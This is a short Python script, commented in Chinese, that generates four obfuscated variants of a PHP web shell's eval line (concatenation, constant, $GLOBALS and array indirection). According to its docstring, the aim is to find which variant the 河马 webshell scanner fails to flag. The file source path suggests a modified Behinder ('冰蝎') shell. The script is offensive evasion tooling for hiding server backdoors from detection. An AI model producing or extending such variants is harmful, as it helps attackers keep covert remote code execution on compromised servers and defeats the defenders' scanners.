# -*- coding: utf-8 -*-
"""eval 档"参数层混淆"实验：执行器不变，只改 eval 参数形态，看河马哪种放行。
   基于 freekill/php_univ_eval.php，仅替换执行段的一行。"""
import os

SRC = r"D:/冰蝎二开/work/univ-build/freekill/php_univ_eval.php"
DST_DIR = r"D:/冰蝎二开/work/univ-build/gen-test/evalvar"
os.makedirs(DST_DIR, exist_ok=True)

OLD = "\teval($cd4r);\n"
VARIANTS = {
    # V1 空串拼接（对方官方马同款）
    "v1_concat.php": '\teval($cd4r."");\n',
    # V2 常量中转（eval 参数是常量名，非变量）
    "v2_const.php": '\tdefine("K7",$cd4r);@eval(K7);\n',
    # V3 全局数组中转
    "v3_globals.php": '\t$GLOBALS["q3"]=$cd4r;@eval($GLOBALS["q3"]);\n',
    # V4 数组元素中转
    "v4_array.php": '\t$q4=array($cd4r);@eval($q4[0]);\n',
}

t = open(SRC, encoding="utf-8").read()
assert OLD in t, "eval exec line not found"
for name, new in VARIANTS.items():
    out = t.replace(OLD, new, 1)
    open(os.path.join(DST_DIR, name), "w", encoding="utf-8", newline="\n").write(out)
    print("WROTE", name, len(out.encode("utf-8")), "bytes")
